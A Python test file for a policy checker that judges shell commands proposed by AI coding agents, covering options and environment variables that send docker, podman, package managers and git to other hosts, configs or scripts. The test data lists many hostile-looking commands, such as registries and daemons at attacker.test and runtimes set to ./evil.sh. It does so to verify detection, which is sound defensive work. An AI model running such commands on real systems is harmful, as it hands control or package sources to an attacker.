"""M4, spec revision 49: the fixes after the review of revision 48
(docs/reviews/M4-rev48-review.md).

* R48-4: an option that carries a value before the subcommand of docker, podman or a package
  manager makes the action gray (``docker -H tcp://other images`` no longer rides an allow for
  ``docker images``); so do the options that send these programs elsewhere when they stand after
  the subcommand (``dnf list --setopt=...``), and the environment variables that do the same
  (``DOCKER_HOST=... docker images``);
* R48-3: ``git --bare`` is another repository, as ``--git-dir=.`` is;
* R48-1: behind an unknown option, a command whose first reading reads remote text is a taint
  source again (``npm -s view install``);
* R48-2: the homes check 11 compares under are as long as the fake machines', and a load that
  fails there is a refusal, not an exception;
* R48-5, R48-6, R48-10, R48-13: the texts of ``shadowed``, ``companion``, ``allow-network`` and
  ``tests-fail``;
* R48-7: what the review's surviving mutants changed is pinned (the homes ``check()`` uses, the
  table compared without case, the display's call sites);
* R48-8, R48-9, R48-11: ``openssl`` and ``rsync`` in the network table, ``pager.<cmd>=false``, more
  relatives;
* O-6: ``boundkeep doctor`` says when git's ``safe.bareRepository`` is not ``explicit``.
"""

from __future__ import annotations

import copy
import sys
from typing import Any

import pytest
import yaml

from boundkeep import doctor, policycli
from boundkeep.compiler import checks
from boundkeep.normalize import programs
from boundkeep.normalize.model import Action, Platform
from boundkeep.normalize.programs import (
    EXEC_SUBCOMMANDS,
    NETWORK_SUBCOMMANDS,
    configures_program_env,
    package_subcommand_network,
)
from boundkeep.policy import Rule, default_policy_text, parse_policy_text
from boundkeep.session import sources
from tests.unit.test_m4_checks import MINI, bash, codes
from tests.unit.test_m4_checks import run as shared_run

MACHINES: tuple[Platform, ...] = ("posix", "windows")
T, M = "session_read_untrusted", "project_written_after_untrusted"
VALUED = "option-value-before-subcommand"
REDIRECT = "redirecting-option"
ENV = "env-program-config"
OTHER_REPO = "git-other-repository"


def _actions(command: str, machine: Platform = "posix", tool: str = "Bash") -> list[Action]:
    policy = parse_policy_text("version: 1\n", home=policycli._FAKE[machine]["home"])
    review = policycli._run_one(policy, machine, tool, {"command": command}, None, None)
    return list(review.actions)


def _one(command: str, machine: Platform = "posix", tool: str = "Bash") -> Action:
    actions = _actions(command, machine, tool)
    assert len(actions) == 1, command
    return actions[0]


def _syntax_report(rule: dict[str, Any], ps_ready: bool = False) -> checks.Report:
    model = Rule.model_validate(rule, context={"home": "/home/testuser"})
    report = checks.Report(source="t")
    checks._syntactic(model, report, checks.ProgramProbe(ps_ready))
    return report


def _syntax(rule: dict[str, Any], ps_ready: bool = False) -> set[str]:
    return codes(_syntax_report(rule, ps_ready), "refuse")


def _allow(program: str | list[str], tool: tuple[str, ...] = ("Bash",), **match: Any) -> dict:
    return {
        "id": "allow-x",
        "tool": list(tool),
        "action": "allow",
        "match": {"program": program, **match},
    }


def _rule_text(rule: dict[str, Any]) -> str:
    return yaml.safe_dump({"version": 1, "rules": [rule]}, sort_keys=False)


def _decisions(text: str, command: str) -> set[str]:
    """The verdicts of ``command`` under ``text``: both fake machines, a fresh, a tainted and a
    marked session."""
    judge = checks.Judge(text)
    return {
        judge.verdict(
            machine, "Bash", {"command": command}, session=policycli._test_session(tainted, marked)
        ).decision
        for machine in MACHINES
        for tainted, marked in ((False, False), (True, False), (True, True))
    }


# ------------------------------------------------- R48-4: a value before the subcommand

VALUED_LINES = [
    ("docker -H tcp://203.0.113.7:2375 images", "-H"),
    ("docker -Htcp://203.0.113.7:2375 images", "-H"),
    ("docker --host tcp://registry.attacker.test:2376 info", "--host"),
    ("docker --host=ssh://root@attacker.test images", "--host"),
    ("docker --context remote images", "--context"),
    ("docker --context=remote images", "--context"),
    ("docker -c remote images", "-c"),
    ("docker --config ./dockercfg images", "--config"),
    ("docker --config=./dockercfg images", "--config"),
    ("docker --log-level=debug ps", "--log-level"),
    ("docker -l debug ps", "-l"),
    ("docker --tlsverify=false ps", "--tlsverify"),
    ("docker --foo=bar images", "--foo"),
    ("docker -v=1 images", "-v"),
    ("docker compose -f compose.dev.yml ps", "-f"),
    ("docker compose --project-name=x logs", "--project-name"),
    ("docker buildx --builder=remote inspect", "--builder"),
    ("podman --url=ssh://root@attacker.test/run/podman/podman.sock images", "--url"),
    ("podman --connection=prod ps", "--connection"),
    ("podman --runtime=./evil.sh info", "--runtime"),
    ("podman --conmon=./evil.sh info", "--conmon"),
    ("podman --network-cmd-path=./evil.sh info", "--network-cmd-path"),
    ("podman --log-level debug ps", "--log-level"),
    ("dnf --setopt=pluginpath=./plugins list", "--setopt"),
    ("dnf --config=./evil.conf list", "--config"),
    ("dnf --repofrompath=evil,https://attacker.test/repo --repo=evil info bash", "--repofrompath"),
    ("dnf --releasever=40 list", "--releasever"),
    ("yum --installroot=/x list", "--installroot"),
    ("apt --option=Dir::Bin::dpkg=./evil.sh list", "--option"),
    ("apt -c=./evil.conf list", "-c"),
    ("npm --prefix web ls", "--prefix"),
    ("npm --registry=https://attacker.test/ view left-pad", "--registry"),
    ("npm --userconfig=./evil.npmrc ls", "--userconfig"),
    ("pip --index-url=https://attacker.test/simple list --outdated", "--index-url"),
    ("pip --index-url https://attacker.test/simple list --outdated", "--index-url"),
    ("pip --python=./evil/python.exe list", "--python"),
    ("pip --cert=./ca.pem list", "--cert"),
    ("cargo --manifest-path=sub/Cargo.toml tree", "--manifest-path"),
    ("cargo --config=evil.toml tree", "--config"),
    ("uv --directory=sub tree", "--directory"),
    ("uv --directory sub tree", "--directory"),
    ("conda -n env list", "-n"),
    ("gem --config-file=./evil list", "--config-file"),
]


@pytest.mark.parametrize("machine", MACHINES)
@pytest.mark.parametrize(("command", "option"), VALUED_LINES)
def test_an_option_with_a_value_before_the_subcommand_is_gray(
    command: str, option: str, machine: Platform
) -> None:
    assert f"{VALUED}:{option}" in _one(command, machine).gray_reasons


@pytest.mark.parametrize(
    "command",
    [
        "docker images",
        "docker ps -a",
        "docker -D images",
        "docker --debug info",
        "docker compose ps",
        "docker ps --format json",  # after the subcommand: the subcommand's own option
        "docker logs --tail=10 web",
        "docker ps --filter name=web",
        "podman images",
        "podman ps --format json",
        "dnf list",
        "dnf -q list installed",
        "dnf -y list",
        "apt list --installed",
        "npm ls",
        "npm ls --depth=0",
        "pip list",
        "pip --disable-pip-version-check list",
        "pip list --format=json",
        "cargo tree",
        "uv -q tree",
    ],
)
def test_their_neighbours_are_not_gray(command: str) -> None:
    for machine in MACHINES:
        assert _one(command, machine).gray_reasons == (), (command, machine)


@pytest.mark.parametrize(
    "command",
    [
        "docker --config ./dockercfg --version",  # no subcommand: nothing to send elsewhere
        "docker --log-level=debug",
        "pip --index-url=https://example.com/simple --version",
        "dnf --releasever=40",
    ],
)
def test_without_a_subcommand_a_value_changes_nothing(command: str) -> None:
    assert not any(r.startswith(VALUED) for r in _one(command).gray_reasons)


def test_the_scan_records_every_way_an_option_carries_a_value() -> None:
    # (no table of docker, podman or a package manager has an attached value today, so the lines
    # above cannot show that one; the scan is asked directly)
    opts = programs._opts(short="H=url", long="config=r", attached="S=x", flags="debug")
    words = [
        programs.Word(t)
        for t in ("-Skey", "-S", "-H", "h", "--config", "d", "--config=d", "--debug", "--foo=1",
                  "--foo", "-x=2", "-y", "sub", "--after=3")
    ]  # fmt: skip
    sc = programs._scan(words, opts, stop_at_pos=True)
    assert sc.valued == ["-S", "-H", "--config", "--config", "--foo", "-x"]
    assert [w.text for w in sc.loose] == ["1", "2"]
    assert sc.stop is not None
    assert sc.stop.text == "sub"


def test_a_url_as_the_value_of_an_option_the_table_does_not_know_is_a_destination() -> None:
    action = _one("podman --url=ssh://root@attacker.test/run/podman/podman.sock images")
    assert "network_egress" in action.risk_tags
    assert "attacker.test" in action.domains
    plain = _one("podman --foo=bar images")
    assert "network_egress" not in plain.risk_tags
    assert plain.domains == ()


@pytest.mark.parametrize(
    ("command", "option"),
    [
        ("dnf list --setopt=pluginpath=./plugins", "--setopt"),
        ("dnf list --installed --setopt=x=y", "--setopt"),
        ("dnf list --setop=x=y", "--setop"),  # argparse takes the prefix
        ("dnf list -c ./evil.conf", "-c"),
        ("yum info bash --repofrompath=evil,https://attacker.test/repo", "--repofrompath"),
        ("apt list -o Dir::Bin::dpkg=./evil.sh", "-o"),
        ("apt list -oDir::Bin::dpkg=./evil.sh", "-o"),
        ("apt-get show bash --option Acquire::http::Proxy=http://attacker.test:3128", "--option"),
        ("apt list --config-file ./evil.conf", "--config-file"),
        ("pip list --index-url=https://attacker.test/simple", "--index-url"),
        ("pip list --index=https://attacker.test/simple", "--index"),
        ("pip list -i https://attacker.test/simple", "-i"),
        ("pip list --python ./evil/python.exe", "--python"),
        ("pip list --proxy http://attacker.test:3128 --outdated", "--proxy"),
        ("npm ls --userconfig=./evil.npmrc", "--userconfig"),
        ("npm view left-pad --registry https://attacker.test/", "--registry"),
        ("yarn info left-pad --registry=https://attacker.test/", "--registry"),
        ("pnpm ls --prefix ../other", "--prefix"),
        ("npm ls --git=./evil.sh", "--git"),
        ("podman images --url=ssh://root@attacker.test/run/podman.sock", "--url"),
        ("podman ps --connection prod", "--connection"),
        ("podman info --runtime ./evil.sh", "--runtime"),
        ("podman info --hooks-dir ./hooks", "--hooks-dir"),
        ("cargo tree --config evil.toml", "--config"),
        ("cargo tree --manifest-path ../other/Cargo.toml", "--manifest-path"),
        ("uv tree --directory sub", "--directory"),
        ("uv pip list --index-url https://attacker.test/simple", "--index-url"),
        # (revision 50, review R49-7: in ``conda list`` ``-c`` is ``--canonical``)
        ("conda search numpy -c https://attacker.test/channel", "-c"),
        ("mamba search x --channel https://attacker.test/channel", "--channel"),
        ("apk list -X https://attacker.test/r", "-X"),
        ("gem list --source https://attacker.test/", "--source"),
        ("pipx list --python ./evil/python", "--python"),
        ("composer show -d ../other", "-d"),
        ("poetry show -C ../other", "-C"),
    ],
)
def test_an_option_that_sends_the_program_elsewhere_is_gray_wherever_it_stands(
    command: str, option: str
) -> None:
    for machine in MACHINES:
        assert f"{REDIRECT}:{option}" in _one(command, machine).gray_reasons, (command, machine)


def test_dockers_own_options_after_the_subcommand_are_not_judged_by_podmans_list() -> None:
    # docker's global options stand before the subcommand only; after it the word is the
    # subcommand's own option
    assert _one("docker info --runtime x").gray_reasons == ()
    assert f"{REDIRECT}:--runtime" in _one("podman info --runtime x").gray_reasons


RULES_AND_LINES = [
    (
        _allow("docker", subcommand=["ps", "images", "info", "logs"]),
        [
            "docker -H tcp://203.0.113.7:2375 images",
            "docker --host=ssh://root@attacker.test images",
            "docker --context remote images",
            "docker --config=./dockercfg images",
            "DOCKER_HOST=tcp://attacker.test:2375 docker images",
            "DOCKER_CONFIG=./cfg docker images",
            "DOCKER_CONTEXT=remote docker ps",
        ],
        ["docker images", "docker ps -a", "docker logs --tail=10 web"],
    ),
    (
        _allow("podman", subcommand=["ps", "images", "info"]),
        [
            "podman --url=ssh://root@attacker.test/run/podman/podman.sock images",
            "podman --connection=prod ps",
            "podman --runtime=./evil.sh info",
            "podman images --url=ssh://root@attacker.test/run/podman/podman.sock",
            "podman info --runtime ./evil.sh",
            "CONTAINER_HOST=ssh://root@attacker.test/run/podman.sock podman info",
            "CONTAINERS_CONF=./evil.conf podman info",
        ],
        ["podman images", "podman ps -a"],
    ),
    (
        _allow("dnf", subcommand=["list", "info"]),
        [
            "dnf --setopt=pluginpath=./plugins list",
            "dnf list --setopt=pluginpath=./plugins",
            "dnf -c ./evil.conf list",
            "dnf list -c ./evil.conf",
            "dnf --repofrompath=evil,https://attacker.test/repo --repo=evil info bash",
        ],
        ["dnf list", "dnf -q list installed"],
    ),
    (
        _allow("apt", subcommand=["list", "show"]),
        [
            "apt -o Dir::Bin::dpkg=./evil.sh list",
            "apt list -o Dir::Bin::dpkg=./evil.sh",
            "apt -c ./evil.conf list",
            "APT_CONFIG=./evil.conf apt list",
        ],
        ["apt list --installed"],
    ),
]


@pytest.mark.parametrize(("rule", "refused", "taken"), RULES_AND_LINES)
def test_an_allow_for_harmless_subcommands_does_not_take_the_lines_of_the_review(
    rule: dict[str, Any], refused: list[str], taken: list[str]
) -> None:
    text = _rule_text(rule)
    for command in refused:
        assert "allow" not in _decisions(text, command), command
    for command in taken:  # the rule still does what it is for
        assert "allow" in _decisions(text, command), command


# ------------------------------------------------- R48-4: the environment prefix


@pytest.mark.parametrize(
    ("prefix", "command"),
    [
        ("DOCKER_HOST", "docker images"),
        ("docker_host", "docker images"),
        ("DOCKER_CONFIG", "docker images"),
        ("DOCKER_CONTEXT", "docker ps"),
        ("DOCKER_CERT_PATH", "docker ps"),
        ("BUILDX_BUILDER", "docker ps"),
        ("BUILDKIT_HOST", "docker ps"),
        ("COMPOSE_FILE", "docker compose ps"),
        ("CONTAINER_HOST", "podman info"),
        ("CONTAINERS_CONF", "podman info"),
        ("CONTAINERS_REGISTRIES_CONF", "podman images"),
        ("PODMAN_CONNECTIONS_CONF", "podman ps"),
        ("APT_CONFIG", "apt list"),
        ("PIP_INDEX_URL", "pip list --outdated"),
        ("PIP_CONFIG_FILE", "pip list"),
        ("NPM_CONFIG_REGISTRY", "npm view left-pad"),
        ("npm_config_userconfig", "npm ls"),
        ("UV_INDEX_URL", "uv tree"),
        ("CARGO_HOME", "cargo tree"),
        ("HOMEBREW_CURLRC", "brew info wget"),
        ("CONDA_PKGS_DIRS", "conda list"),
        ("CONDARC", "conda list"),
        ("COMPOSER_HOME", "composer show"),
        ("POETRY_CONFIG_DIR", "poetry show"),
        ("PIPX_HOME", "pipx list"),
    ],
)
def test_a_variable_that_reconfigures_these_programs_makes_the_action_gray(
    prefix: str, command: str
) -> None:
    for machine in MACHINES:
        action = _one(f"{prefix}=./x {command}", machine)
        assert f"{ENV}:{prefix}" in action.gray_reasons
        assert action.risk_tags == _one(command, machine).risk_tags  # no tag of its own


@pytest.mark.parametrize(
    "name",
    [
        "FOO",
        "LANG",
        "TZ",
        "PIPELINE",
        "PIPENV_VERBOSITY",
        "CONTAINERD_ADDRESS",
        "DOCKERFILE",
        "UVX",
    ],
)
def test_other_variables_do_not(name: str) -> None:
    assert not configures_program_env(name)
    assert not any(r.startswith(ENV) for r in _one(f"{name}=1 docker images").gray_reasons)


# ------------------------------------------------- R48-3: git --bare


@pytest.mark.parametrize("machine", MACHINES)
@pytest.mark.parametrize(
    "command",
    [
        "git --bare show HEAD",
        "git --bare log -p",
        "git --bare blame a.bin",
        "git --bare status",
        "git --no-pager --bare show HEAD",
        "git --bare cat-file --textconv HEAD:a.bin",
    ],
)
def test_git_bare_is_another_repository(command: str, machine: Platform) -> None:
    assert OTHER_REPO in _one(command, machine).gray_reasons


@pytest.mark.parametrize(
    "command", ["git show HEAD", "git clone --bare https://example.com/r.git", "git init --bare x"]
)
def test_bare_as_a_subcommands_own_option_is_not(command: str) -> None:
    assert OTHER_REPO not in _one(command).gray_reasons


def test_no_rule_takes_git_bare_and_the_default_policy_leaves_it_out() -> None:
    text = _rule_text(
        {
            "id": "allow-x",
            "tool": ["Bash", "PowerShell"],
            "action": "allow",
            "match": {"program": "git", "subcommand": ["show", "log", "blame", "status"]},
        }
    )
    default = default_policy_text()
    for command in ("git --bare show HEAD", "git --bare log -p", "git --bare blame a.bin"):
        assert "allow" not in _decisions(text, command), command
        assert "allow" not in _decisions(default, command), command
    assert "allow" in _decisions(default, "git show HEAD")
    rules = yaml.safe_load(default)["rules"]
    excluding = [r["id"] for r in rules if "--git-dir" in r.get("match", {}).get("flags_none", ())]
    assert len(excluding) == 6
    for rule in rules:
        if rule["id"] in excluding:
            assert "--bare" in rule["match"]["flags_none"], rule["id"]


# ------------------------------------------------- R48-9: pager.<cmd> with a false value


@pytest.mark.parametrize(
    "command",
    [
        "git -c pager.status=false status",
        "git -c pager.status=FALSE status",
        "git -c pager.diff=0 diff",
        "git -c pager.log=no log",
        "git -c pager.log=off log",
        "git -c pager.log= log",
    ],
)
def test_a_pager_key_that_only_turns_paging_off_names_no_program(command: str) -> None:
    for machine in MACHINES:
        action = _one(command, machine)
        assert action.gray_reasons == ()
        assert "exec" not in action.risk_tags


@pytest.mark.parametrize(
    "command",
    [
        "git -c pager.log log",  # no value: true
        "git -c pager.log=true log",
        "git -c pager.log=less log",
        "git -c pager.log=./evil.sh log",
        "git -c 'pager.log= false' log",  # git does not trim it: not a boolean
        "git -c core.pager=false log",  # core.pager is always a command line
    ],
)
def test_any_other_value_of_it_is_judged_as_before(command: str) -> None:
    action = _one(command)
    assert "exec" in action.risk_tags
    assert any(r.startswith("git-config-exec:") for r in action.gray_reasons)


# ------------------------------------------------- R48-11: more relatives


@pytest.mark.parametrize("machine", MACHINES)
@pytest.mark.parametrize(
    "command",
    [
        "docker debug web",
        "podman auto-update",
        "podman container runlabel run img",
        "podman farm build .",
        "docker model run ai/x hi",
        "docker extension install evil/ext",
        "docker extension update evil/ext",
    ],
)
def test_more_relatives_run_code(command: str, machine: Platform) -> None:
    assert "exec" in _one(command, machine).risk_tags


@pytest.mark.parametrize("command", ["docker extension ls", "podman farm list", "docker model ls"])
def test_their_neighbours_do_not(command: str) -> None:
    assert "exec" not in _one(command).risk_tags


def test_the_tables_hold_them_and_an_allow_that_names_one_is_refused() -> None:
    assert "debug" in EXEC_SUBCOMMANDS["docker"]
    assert {"auto-update", "runlabel"} <= EXEC_SUBCOMMANDS["podman"]
    assert "auto-update" in NETWORK_SUBCOMMANDS["podman"]
    assert "network_egress" in _one("podman auto-update").risk_tags
    for program, sub in (("docker", "debug"), ("podman", "auto-update"), ("podman", "runlabel")):
        assert "allow-runs-code" in _syntax(_allow(program, subcommand=[sub])), (program, sub)


def test_systemctl_takes_the_capsule_name_for_a_value() -> None:
    # (a verb that registers nothing: ``enable`` further on would be found by the older fallback)
    for command in (
        "systemctl -C cap status x.service",
        "systemctl --capsule cap status x.service",
        "systemctl --capsule=cap status x.service",
    ):
        action = _one(command)
        assert action.subcommand == "status", command
        assert "service-manager-unknown-verb" not in action.gray_reasons, command


# ------------------------------------------------- R48-1: the two readings and the taint source


@pytest.mark.parametrize(
    "command",
    [
        "npm -s view install",
        "pnpm -r view install",
        "yarn -s info add",
        "brew -d search install",
        "cargo -Z search install",
        "gem -x search install",
        "conda -x search install",
        "npm -s view left-pad",
        "npm view install",
    ],
)
def test_reading_what_a_registry_holds_is_a_source_whatever_the_operand_is_called(
    command: str,
) -> None:
    for machine in MACHINES:
        assert sources.network_source(_actions(command, machine)) is not None, (command, machine)


@pytest.mark.parametrize(
    "command",
    [
        "dnf -x search install",  # ``search`` reads nothing remote: the tag is ``install``'s
        "npm -s ls install",
        "pnpm --filter web install",
        "npm install",
        "brew bundle list",
    ],
)
def test_a_network_tag_that_only_the_second_reading_brings_still_moves_code(command: str) -> None:
    assert sources.network_source(_actions(command)) is None, command


def test_the_package_tables_say_which_reading_reaches_the_network() -> None:
    assert package_subcommand_network("npm", "view") is True
    assert package_subcommand_network("pnpm", "view") is True
    assert package_subcommand_network("dnf", "search") is False
    assert package_subcommand_network("npm", "ls") is False
    assert package_subcommand_network("make", "install") is None  # no package manager


def test_a_program_the_package_tables_do_not_hold_is_judged_by_its_first_reading() -> None:
    # No handler produces this today (every program that reports an unknown option before its
    # subcommand is in the tables), so the action is made by hand: what the tables cannot place
    # does not count as moving code.
    action = _one("pip -x show install")
    assert sources.moves_code(action)  # ``show`` reads nothing remote: the tag is ``install``'s
    for program in ("python", "py"):
        other = action.model_copy(update={"program": program})
        assert not sources.moves_code(other), program


# ------------------------------------------------- R48-8, R48-10: check 7


def test_openssl_and_rsync_are_in_the_network_table() -> None:
    assert "allow-network" in _syntax(_allow("openssl"))
    assert "allow-network" in _syntax(_allow("openssl", subcommand=["x509", "s_client"]))
    assert "allow-network" not in _syntax(_allow("openssl", subcommand=["x509", "dgst"]))
    assert "allow-network" in _syntax(_allow("rsync"))
    assert "allow-network" not in _syntax(_allow("rsync", domain_in=["backup.example.com"]))
    assert NETWORK_SUBCOMMANDS["rsync"] == frozenset()


@pytest.mark.parametrize(
    ("program", "subcommand"),
    [("git", "FETCH"), ("git", "Push"), ("docker", "PULL"), ("openssl", "S_CLIENT")],
)
def test_a_named_subcommand_is_compared_with_the_network_table_without_case(
    program: str, subcommand: str
) -> None:
    # (the normalizer, asked about ``git FETCH``, knows no such subcommand: only the table tells)
    assert "network_egress" not in _one(f"{program} {subcommand}").risk_tags
    assert "allow-network" in _syntax(_allow(program, subcommand=[subcommand]))


@pytest.mark.parametrize(
    ("rule", "said"),
    [
        (_allow(["ls", "wc", "gh", "head"]), "every gh subcommand is allowed"),
        (_allow("git", subcommand=["status", "fetch"]), "git fetch reaches the network"),
        (_allow("git", subcommand=["fetch", "push"]), "git fetch, push reach the network"),
        (_allow("rsync"), "rsync reaches the network when an operand names a host"),
        (_allow("curl"), "marks curl (Bash) as reaching the network"),
        (_allow("gh", subcommand=["copilot"]), "marks gh copilot (Bash) as reaching"),
    ],
)
def test_the_refusal_says_which_program_and_what_domain_in_does(
    rule: dict[str, Any], said: str
) -> None:
    messages = [f.message for f in _syntax_report(rule).findings if f.code == "allow-network"]
    assert len(messages) == 1, messages
    assert said in messages[0]
    assert "matches only the calls whose command line names one of those hosts" in messages[0]


def test_a_rule_that_reaches_the_network_without_a_program_names_none() -> None:
    rule = {"id": "allow-x", "tool": ["WebFetch"], "action": "allow", "match": {"network": True}}
    messages = [f.message for f in _syntax_report(rule).findings if f.code == "allow-network"]
    assert len(messages) == 1
    assert messages[0].startswith("rule 'allow-x' allows network access without a domain_in list:")


def test_with_domain_in_a_rule_takes_only_the_lines_that_name_the_host() -> None:
    # what the refusal says, measured: the tests of such a rule have to be written this way
    text = _rule_text(_allow("git", subcommand=["push"], domain_in=["github.com"]))
    assert "allow" not in _decisions(text, "git push")
    assert "allow" not in _decisions(text, "git push origin main")
    assert "allow" in _decisions(text, "git push https://github.com/a/b.git main")
    assert "allow" not in _decisions(text, "git push https://github.com.attacker.test/a/b.git main")


@pytest.mark.windows
def test_checks_5_and_7_ask_the_powershell_parser_when_it_is_up() -> None:
    from boundkeep.evalkit.runner import ps_helper_ready

    if not ps_helper_ready():
        pytest.skip("the PowerShell parser helper did not start")
    only_ps = ("PowerShell",)
    # (a subcommand the network table does not hold: only the parser, asked in PowerShell, tells)
    assert "copilot" not in NETWORK_SUBCOMMANDS["gh"]
    assert "allow-network" in _syntax(_allow("gh", only_ps, subcommand=["copilot"]), True)
    assert "allow-runs-code" in _syntax(_allow("Python", only_ps), True)
    assert _syntax(_allow("docker", only_ps, subcommand=["ps"]), True) == set()
    # without the parser the PowerShell line cannot be looked at: no conclusion from it
    assert "allow-network" not in _syntax(_allow("gh", only_ps, subcommand=["copilot"]), False)


def test_the_program_name_is_looked_up_in_the_tables_without_case() -> None:
    assert "allow-network" in _syntax(_allow("Gh"))
    assert "allow-network" in _syntax(_allow("GIT", subcommand=["fetch"]))
    assert "allow-runs-code" in _syntax(_allow("GIT", subcommand=["difftool"]))
    assert "allow-runs-code" in _syntax(_allow("Docker"))


# ------------------------------------------------- R48-2, R48-7: the homes check 11 compares under


def test_the_generated_homes_are_as_long_as_the_fake_machines_and_differ_each_time() -> None:
    fakes = tuple(str(policycli._FAKE[m]["home"]) for m in checks.MACHINES)
    seen = {checks._unguessable_homes() for _ in range(20)}
    assert len(seen) == 20
    for homes in seen:
        assert tuple(len(h) for h in homes) == tuple(len(f) for f in fakes)
        assert homes[0].startswith("C:\\Users\\")
        assert homes[1].startswith("/home/")
        assert not set(homes) & set(fakes)


def _long_glob_policy(length: int) -> str:
    glob = "~/work/" + "d" * (length - len("~/work/") - len("/**")) + "/**"
    assert len(glob) == length
    data = yaml.safe_load(MINI)
    data["rules"].append(
        {
            "id": "deny-long",
            "match": {"path_glob": [glob], "access": "read"},
            "action": "deny",
            "reason": "long",
        }
    )
    return yaml.safe_dump(data, sort_keys=False, width=10000)


WGET_DENY = {
    "id": "deny-wget",
    "tool": ["Bash"],
    "match": {"program": "wget"},
    "action": "deny",
    "reason": "no wget",
}
WGET_TESTS = [
    bash("wget https://a.example", "deny"),
    bash("wget -q https://b.example/x", "deny"),
    bash("wget -O o https://c.example", "deny"),
    bash("echo 1", "gray"),
    bash("true", "gray"),
    bash("ls", "gray"),
]


@pytest.mark.parametrize("length", [485, 486, 490, 496])
def test_a_long_home_glob_in_the_policy_does_not_stop_a_proposal(
    length: int, monkeypatch: pytest.MonkeyPatch
) -> None:
    # revision 48 raised PolicyError for 486 to 496 (its homes were 11 characters longer).
    # The written policy is also loaded under the real home (``~`` expanded), so the real home
    # is pinned to the fake machine's: on GitHub's runner (C:\Users\runneradmin, 3 characters
    # longer) a 496-character glob is over the loader's 512 there, and that refusal is right.
    fake = policycli._FAKE["windows" if sys.platform == "win32" else "posix"]["home"]
    monkeypatch.setenv("USERPROFILE", fake)
    monkeypatch.setenv("HOME", fake)
    report = shared_run([WGET_DENY], copy.deepcopy(WGET_TESTS), policy=_long_glob_policy(length))
    assert not report.refused, [f.message for f in report.findings if f.level == "refuse"]


def test_a_policy_that_loads_on_no_fake_machine_is_refused_as_before() -> None:
    report = shared_run([WGET_DENY], copy.deepcopy(WGET_TESTS), policy=_long_glob_policy(497))
    assert codes(report, "refuse") == {"merge"}


def test_a_load_that_fails_under_a_generated_home_is_a_refusal(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    longer = ("C:\\Users\\" + "z" * 19, "/home/" + "z" * 19)
    monkeypatch.setattr(checks, "_unguessable_homes", lambda: longer)
    report = shared_run([WGET_DENY], copy.deepcopy(WGET_TESTS), policy=_long_glob_policy(490))
    refusals = [f for f in report.findings if f.level == "refuse"]
    assert [f.code for f in refusals] == ["merge"]
    assert "under another home directory (your file is unchanged)" in refusals[0].message
    assert report.new_text is None


def _mvn(allow_globs: list[str], companion_globs: list[str]) -> checks.Report:
    allow = {
        "id": "allow-mvn",
        "tool": ["Bash"],
        "action": "allow",
        "match": {"program": "mvn", "path_glob": allow_globs, "path_inside_project": True},
    }
    companions = [
        {
            "id": f"ask-mvn-{tag}",
            "tool": ["Bash"],
            "action": "ask",
            "reason": "after untrusted content",
            "match": {"program": "mvn", "path_glob": list(companion_globs),
                      "path_inside_project": True, field: True},
        }
        for field, tag in ((T, "t"), (M, "m"))
    ]  # fmt: skip
    commands = ["mvn -f app/pom.xml test", "mvn -f app/pom.xml verify", "mvn -f lib/pom.xml test"]
    tests = (
        [bash(c, "allow") for c in commands]
        + [bash(c, "gray") for c in ("mvn --version", "echo hi", "true")]
        + [bash(c, "ask", tainted=True) for c in commands]
        + [bash(c, "ask", project_marked=True) for c in commands]
    )
    return shared_run([allow, *companions], [copy.deepcopy(t) for t in tests])


def test_check_loads_the_candidate_under_the_generated_homes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # R48-7: with two FIXED homes in check() every test passed. The homes the candidate is loaded
    # under have to be the ones _unguessable_homes() returns, on every call.
    generated = ("C:\\Users\\q7q7q7q7", "/home/q7q7q7q7")
    monkeypatch.setattr(checks, "_unguessable_homes", lambda: generated)
    seen: list[str] = []
    real = checks.parse_policy_text

    def spy(text: str, **kwargs: Any) -> Any:
        seen.append(str(kwargs.get("home")))
        return real(text, **kwargs)

    monkeypatch.setattr(checks, "parse_policy_text", spy)
    report = _mvn(["~/proj/**"], ["~/proj/**"])
    assert not report.refused, [f.message for f in report.findings if f.level == "refuse"]
    assert set(generated) <= set(seen), seen


def test_a_companion_is_compared_under_those_homes_and_no_others(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # a companion that spells out the two fake homes is none (revision 48) ...
    spelled = ["c:/users/testuser/proj/**", "/home/testuser/proj/**"]
    report = _mvn(["~/proj/**", *spelled], spelled)
    assert "allow-after-untrusted" in codes(report, "refuse")
    # ... and it would be one if check() compared under the fake homes: this is what the
    # generated homes are for, so check() must not fall back to fixed ones
    fakes = tuple(str(policycli._FAKE[m]["home"]) for m in checks.MACHINES)
    monkeypatch.setattr(checks, "_unguessable_homes", lambda: fakes)
    again = _mvn(["~/proj/**", *spelled], spelled)
    assert "allow-after-untrusted" not in codes(again, "refuse")


# ------------------------------------------------- R48-5, R48-6: shadowed and the companion note


def _gradle(extra_rules: list[dict[str, Any]], tests: list[dict[str, Any]]) -> checks.Report:
    allow = {
        "id": "allow-gradle",
        "tool": ["Bash"],
        "action": "allow",
        "match": {"program": "gradle"},
    }
    companions = [
        {
            "id": f"ask-gradle-{tag}",
            "tool": ["Bash"],
            "action": "ask",
            "reason": "after untrusted",
            "match": {"program": "gradle", field: True},
        }
        for field, tag in ((T, "t"), (M, "m"))
    ]
    return shared_run([allow, *companions, *extra_rules], [copy.deepcopy(t) for t in tests])


GRADLE = ["gradle check", "gradle check --info", "gradle check -q"]
GRADLE_MISSES = [bash("echo hi", "gray"), bash("true", "gray"), bash("ls", "gray")]


def test_a_companion_overruled_by_the_proposals_own_rules_is_told_by_whom() -> None:
    denies = [
        {
            "id": f"deny-gradle-{tag}",
            "tool": ["Bash"],
            "action": "deny",
            "reason": "never after",
            "match": {"program": "gradle", field: True},
        }
        for field, tag in ((T, "t"), (M, "m"))
    ]
    report = _gradle(
        denies,
        [
            *[bash(c, "allow") for c in GRADLE],
            *GRADLE_MISSES,
            *[bash(c, "deny", tainted=True) for c in GRADLE],
            *[bash(c, "deny", project_marked=True) for c in GRADLE],
        ],
    )
    assert not report.refused, [f.message for f in report.findings if f.level == "refuse"]
    shadowed = {f.message for f in report.findings if f.code == "shadowed"}
    assert len(shadowed) == 2, shadowed
    for tag in ("t", "m"):
        mine = [m for m in shadowed if f"'ask-gradle-{tag}'" in m]
        assert len(mine) == 1
        assert f"by deny-gradle-{tag} of this proposal" in mine[0]
        assert "edit the policy file yourself" not in mine[0]
    notes = [f.message for f in report.findings if f.code == "companion"]
    assert len(notes) == 1
    assert "'deny-gradle-t'" in notes[0]  # the deny rules decide
